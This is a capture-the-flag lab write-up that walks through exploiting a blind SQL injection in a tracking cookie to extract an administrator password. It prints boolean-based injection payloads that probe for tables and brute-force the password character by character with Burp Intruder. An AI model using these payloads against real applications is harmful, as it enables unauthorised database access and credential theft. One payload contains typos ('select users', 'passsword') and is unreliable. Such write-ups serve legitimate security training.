Lab: Blind SQL injection with conditional responses

This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
The results of the SQL query are not returned, and no error messages are displayed. But the application includes a Welcome back message in the page if the query returns any rows.
The database contains a different table called users, with columns called username and password. You need to exploit the blind SQL injection vulnerability to find out the password of the administrator user.

To solve the lab, log in as the administrator user. 
![before solve](image/sql11b.png)
1.To solve this lab we should identify the tracking id  , use simle payload like, tracking 'and 1=1-- to identify id is exist because 1=1-- always true and if we change 1=0-- is false because id is not exist.

![proses](image/sql11p1.png)
2.confirm that we have a users table
'and (select 'x' from users LIMIT 1)='x' -- ,x is represent any value. users table is exists
![proses](image/sql11p2.png)

3.confirm username administrator is exist: 'and (select username from users where username ='administrator')='administrator'--
administrator user is exists
![proses](image/sql11p3.png)

4.enumerate the password of the administrator user
'and (select users from users where username ='administrator' and LENGTH(passsword)>1)='administrator'--

5.bruceforce the password characters
'and (select substring(password,1,1) from users where username='administrator')='a'--
Because  I use the Community Edition, it takes a bit longer to complete the brute force.
![Bruce force](image/sql11bruce.png)
Because when we use intruder it's take a long time so i use burp Turbo intruder
![Burpforce](image/sql11i.png)
the password is=ezngbh91sjxzyvz1pqll
And Boom After take a long time finally we solve the lab
![solved](image/sql11after.png)